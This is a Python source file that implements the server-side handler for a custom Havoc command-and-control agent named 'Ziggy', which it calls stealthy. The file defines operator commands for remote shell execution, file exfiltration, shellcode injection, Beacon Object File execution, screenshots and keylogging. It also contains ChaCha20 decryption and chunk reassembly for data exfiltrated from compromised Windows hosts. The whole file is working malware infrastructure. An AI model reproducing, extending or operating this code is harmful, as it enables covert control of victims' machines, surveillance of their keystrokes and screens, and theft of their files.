from base64 import b64decode, b64encode
import json
import struct
from havoc.service import HavocService
from havoc.agent import *
import os 
import time

# Standard Havoc Command IDs
COMMAND_REGISTER         = 0x100
COMMAND_GET_JOB          = 0x101
COMMAND_NO_JOB           = 0x102

# Agent Control (0x01 - 0x0F)
COMMAND_SLEEP            = 0x01
COMMAND_EXIT             = 0x02 # SYS_DIE
COMMAND_INFO             = 0x03 # SYS_INFO

# Process (0x10 - 0x1F)
COMMAND_PROC_LIST        = 0x10
COMMAND_PROC_KILL        = 0x11
COMMAND_SHELL            = 0x12 # PROC_SPAWN

# File System (0x20 - 0x2F)
COMMAND_FS_LS            = 0x20
COMMAND_FS_DOWNLOAD      = 0x21
COMMAND_FS_UPLOAD        = 0x22

# Injection & Tasking (0x30 - 0x3F)
COMMAND_INJ_SHELLCODE    = 0x30
COMMAND_INJ_BOF          = 0x32

# Post-Exploitation (0x40 - 0x4F)
COMMAND_PEX_SCREENSHOT   = 0x40
COMMAND_PEX_KEYLOG       = 0x41

# Internal Exfiltration IDs (Agent -> C2)
EXFIL_ID_QUICKSHOT       = 0x1337
EXFIL_ID_FRAGMENT        = 0x1338

# ============================
# ===== ChaCha20 Helpers =====
# ============================

def chacha20_quarter_round(x, a, b, c, d):
    x[a] = (x[a] + x[b]) & 0xFFFFFFFF
    x[d] = x[d] ^ x[a]
    x[d] = ((x[d] << 16) & 0xFFFFFFFF) | (x[d] >> 16)
    x[c] = (x[c] + x[d]) & 0xFFFFFFFF
    x[b] = x[b] ^ x[c]
    x[b] = ((x[b] << 12) & 0xFFFFFFFF) | (x[b] >> 20)
    x[a] = (x[a] + x[b]) & 0xFFFFFFFF
    x[d] = x[d] ^ x[a]
    x[d] = ((x[d] << 8) & 0xFFFFFFFF) | (x[d] >> 24)
    x[c] = (x[c] + x[d]) & 0xFFFFFFFF
    x[b] = x[b] ^ x[c]
    x[b] = ((x[b] << 7) & 0xFFFFFFFF) | (x[b] >> 25)

def chacha20_block(key, nonce, counter):
    ctx = [0] * 16
    ctx[0] = 0x61707865
    ctx[1] = 0x3320646e
    ctx[2] = 0x79622d32
    ctx[3] = 0x6b206574
    for i in range(8):
        ctx[4+i] = struct.unpack('<I', key[i*4:i*4+4])[0]
    ctx[12] = counter
    ctx[13] = struct.unpack('<I', nonce[0:4])[0]
    ctx[14] = struct.unpack('<I', nonce[4:8])[0]
    ctx[15] = struct.unpack('<I', nonce[8:12])[0]

    x = list(ctx)
    for _ in range(10):
        chacha20_quarter_round(x, 0, 4, 8, 12)
        chacha20_quarter_round(x, 1, 5, 9, 13)
        chacha20_quarter_round(x, 2, 6, 10, 14)
        chacha20_quarter_round(x, 3, 7, 11, 15)
        chacha20_quarter_round(x, 0, 5, 10, 15)
        chacha20_quarter_round(x, 1, 6, 11, 12)
        chacha20_quarter_round(x, 2, 7, 8, 13)
        chacha20_quarter_round(x, 3, 4, 9, 14)

    res = b""
    for i in range(16):
        res += struct.pack('<I', (x[i] + ctx[i]) & 0xFFFFFFFF)
    return res

def chacha20_xor(data, key, nonce, counter=0):
    output = bytearray()
    for i in range(0, len(data), 64):
        keystream = chacha20_block(key, nonce, counter + (i // 64))
        chunk = data[i:i+64]
        for j in range(len(chunk)):
            output.append(chunk[j] ^ keystream[j])
    return bytes(output)

# ====================
# ===== Commands =====
# ====================

class CommandShell(Command):
    CommandId = COMMAND_SHELL
    Name = "shell"
    Description = "executes commands via cmd.exe"
    Help = "shell [command]"
    NeedAdmin = False
    Params = [
        CommandParam(name="commands", is_file_path=False, is_optional=False)
    ]
    Mitr = []

    def job_generate(self, arguments: dict) -> bytes:
        Task = Packer()
        Task.add_int(self.CommandId) # 4 bytes ID
        Task.add_data(arguments['commands']) # [4 bytes Len][Data]
        return Task.buffer

class CommandDownload(Command):
    CommandId = COMMAND_FS_DOWNLOAD
    Name = "download"
    Description = "exfiltrate a file from the target"
    Help = "download [path_to_file]"
    NeedAdmin = False
    Params = [
        CommandParam(name="path", is_file_path=False, is_optional=False)
    ]
    Mitr = []

    def job_generate(self, arguments: dict) -> bytes:
        Task = Packer()
        Task.add_int(self.CommandId)
        Task.add_data(arguments['path'])
        return Task.buffer

class CommandExit(Command):
    CommandId   = COMMAND_EXIT
    Name        = "exit"
    Description = "terminates the agent"
    Help        = ""
    NeedAdmin   = False
    Mitr        = []
    Params      = []

    def job_generate(self, arguments: dict) -> bytes:
        Task = Packer()
        Task.add_int(self.CommandId)
        Task.add_data("goodbye")
        return Task.buffer

class CommandProcList(Command):
    CommandId  = COMMAND_PROC_LIST
    Name = "ps"
    Description = "list running processes"
    Help = ""
    NeedAdmin = False
    Mitr = []
    Params = []

    def job_generate(self, arguments: dict) -> bytes:
        Task = Packer()
        Task.add_int(self.CommandId)
        Task.add_data("")
        return Task.buffer

class CommandInject(Command):
    CommandId   = COMMAND_INJ_SHELLCODE
    Name = "inject"
    Description = "inject shellcode into a process"
    Help = "inject [path_to_bin]"
    NeedAdmin = False
    Params = [
        CommandParam(name="shellcode", is_file_path=True, is_optional=False)
    ]
    Mitr = []

    def job_generate(self, arguments: dict) -> bytes:
        Task = Packer()
        Task.add_int(self.CommandId)
        Task.add_data(arguments['shellcode'])
        return Task.buffer

class CommandBof(Command):
    CommandId   = COMMAND_INJ_BOF
    Name = "bof"
    Description = "execute a Beacon Object File"
    Help = "bof [path_to_o]"
    NeedAdmin = False
    Params = [
        CommandParam(name="bof_file", is_file_path=True, is_optional=False)
    ]
    Mitr = []

    def job_generate(self, arguments: dict) -> bytes:
        Task = Packer()
        Task.add_int(self.CommandId)
        Task.add_data(arguments['bof_file'])
        return Task.buffer

class CommandScreenshot(Command):
    CommandId   = COMMAND_PEX_SCREENSHOT
    Name = "screenshot"
    Description = "take a screenshot"
    Help = ""
    NeedAdmin = False
    Mitr = []
    Params = []

    def job_generate(self, arguments: dict) -> bytes:
        Task = Packer()
        Task.add_int(self.CommandId)
        Task.add_data("")
        return Task.buffer

class CommandKeylog(Command):
    CommandId   = COMMAND_PEX_KEYLOG
    Name = "keylog"
    Description = "start keylogger"
    Help = "keylog [duration_seconds]"
    NeedAdmin = False
    Params = [
        CommandParam(name="duration", is_file_path=False, is_optional=True)
    ]
    Mitr = []

    def job_generate(self, arguments: dict) -> bytes:
        Task = Packer()
        Task.add_int(self.CommandId)
        duration = arguments.get('duration', '30')
        Task.add_data(duration)
        return Task.buffer

# =======================
# ===== Agent Class =====
# =======================
class ZigAgent(AgentType):
    Name = "Ziggy"
    Author = "@codex_tf2 @ Al130 & Gemini"
    Version = "0.4"
    Description = "Stealthy Zig 0.16.0 Agent with Adaptive Exfiltration"
    MagicValue = 0x41414141

    Arch = ["x64"]
    Formats = [
        {"Name": "Windows DLL", "Extension": "dll"},
        {"Name": "Windows EXE", "Extension": "exe"}
    ]

    BuildingConfig = {
        "Sleep": "5",
        "Jitter": "10"
    }

    Commands = [
        CommandShell(),
        CommandDownload(),
        CommandProcList(),
        CommandInject(),
        CommandBof(),
        CommandScreenshot(),
        CommandKeylog(),
        CommandExit(),
    ]

    def __init__(self):
        super().__init__()
        self.exfil_buffers = {} # FileID -> bytes

    def generate(self, config: dict) -> None:
        self.builder_send_message(config['ClientID'], "Info", "Building Zig Agent...")
        self.builder_send_payload(config['ClientID'], self.Name + ".dll", b"STUB_DATA")

    def response(self, response: dict) -> bytes:
        agent_header = response["AgentHeader"]
        agent_response = b64decode(response["Response"])
        agentjson = json.loads(agent_response)
        
        AgentID = response["AgentHeader"]["AgentID"]
        
        # Base64 decode the inner data field
        inner_data = b64decode(agentjson["data"]) if agentjson["data"] else b""

        if agentjson["task"] == "register":
            print(f"[*] Registering Zig Agent: {AgentID}")
            self.register(agent_header, json.loads(inner_data))
            self.console_message(AgentID, "Good", f"Zig agent {AgentID} registered", "")
            return b'registered'
            
        elif agentjson["task"] == "gettask":
            if len(inner_data) > 0:
                print(f"[*] Parsing multi-task output from Agent {AgentID} ({len(inner_data)} bytes)")
                
                offset = 0
                while offset + 8 <= len(inner_data):
                    task_id = struct.unpack('<I', inner_data[offset:offset+4])[0]
                    data_len = struct.unpack('<I', inner_data[offset+4:offset+8])[0]
                    
                    if offset + 8 + data_len > len(inner_data):
                        print(f"[!] Data length mismatch for Task ID 0x{task_id:X}")
                        break
                    
                    task_data = inner_data[offset+8 : offset+8+data_len]
                    self.handle_task_output(AgentID, task_id, task_data)
                    
                    offset += 8 + data_len
            
            return self.get_task_queue(response["Agent"])

    def handle_task_output(self, AgentID, task_id, data):
        if task_id == EXFIL_ID_QUICKSHOT:
            # Format: [Key (32)][Nonce (12)][EncryptedData]
            key = data[0:32]
            nonce = data[32:44]
            encrypted = data[44:]
            decrypted = chacha20_xor(encrypted, key, nonce)
            
            ts = int(time.time())
            filename = f"exfil_{AgentID}_{ts}.bin"
            with open(filename, "wb") as f:
                f.write(decrypted)
            self.console_message(AgentID, "Good", f"QuickShot exfiltration complete: {filename}", f"Size: {len(decrypted)} bytes")

        elif task_id == EXFIL_ID_FRAGMENT:
            # Format: [Key (32)][CHUNK_HEADER (40)][EncryptedData]
            # CHUNK_HEADER is 40 bytes (u64, u32, u32, u32, u32, [12]u8, [4]padding)
            key = data[0:32]
            header_raw = data[32:72]
            encrypted = data[72:]
            
            # u64 file_id, u32 chunk_index, u32 total_chunks, u32 data_size, u32 checksum
            file_id, chunk_index, total_chunks, data_size, checksum = struct.unpack('<QIIII', header_raw[0:24])
            nonce = header_raw[24:36]
            
            decrypted = chacha20_xor(encrypted, key, nonce, counter=chunk_index)
            
            if file_id not in self.exfil_buffers:
                self.exfil_buffers[file_id] = [None] * total_chunks
            
            self.exfil_buffers[file_id][chunk_index] = decrypted
            
            # Progress message
            self.console_message(AgentID, "Info", f"Received chunk {chunk_index+1}/{total_chunks} for file 0x{file_id:X}", "")

            if all(self.exfil_buffers[file_id]):
                full_data = b"".join(self.exfil_buffers[file_id])
                ts = int(time.time())
                filename = f"exfil_large_{AgentID}_{ts}.bin"
                with open(filename, "wb") as f:
                    f.write(full_data)
                self.console_message(AgentID, "Good", f"Fragment-Stream exfiltration complete: {filename}", f"Total Size: {len(full_data)} bytes")
                del self.exfil_buffers[file_id]

        elif task_id == COMMAND_PEX_SCREENSHOT:
            # Screenshots are BMPs
            ts = int(time.time())
            filename = f"screenshot_{AgentID}_{ts}.bmp"
            with open(filename, "wb") as f:
                f.write(data)
            self.console_message(AgentID, "Good", f"Screenshot saved to {filename} ({len(data)} bytes)", "")

        else:
            # Regular text output
            try:
                text_output = data.decode('utf-8', 'ignore')
                self.console_message(AgentID, "Good", f"Task 0x{task_id:X} Output:", text_output)
            except Exception as e:
                self.console_message(AgentID, "Error", f"Failed to decode task 0x{task_id:X} output", str(e))

def main():
    agent = ZigAgent()
    print("[*] Connecting to Havoc service api")
    havoc_service = HavocService(
        endpoint="wss://127.0.0.1:40056/service-endpoint",
        password="service-password"
    )
    havoc_service.register_agent(agent)

if __name__ == '__main__':
    main()
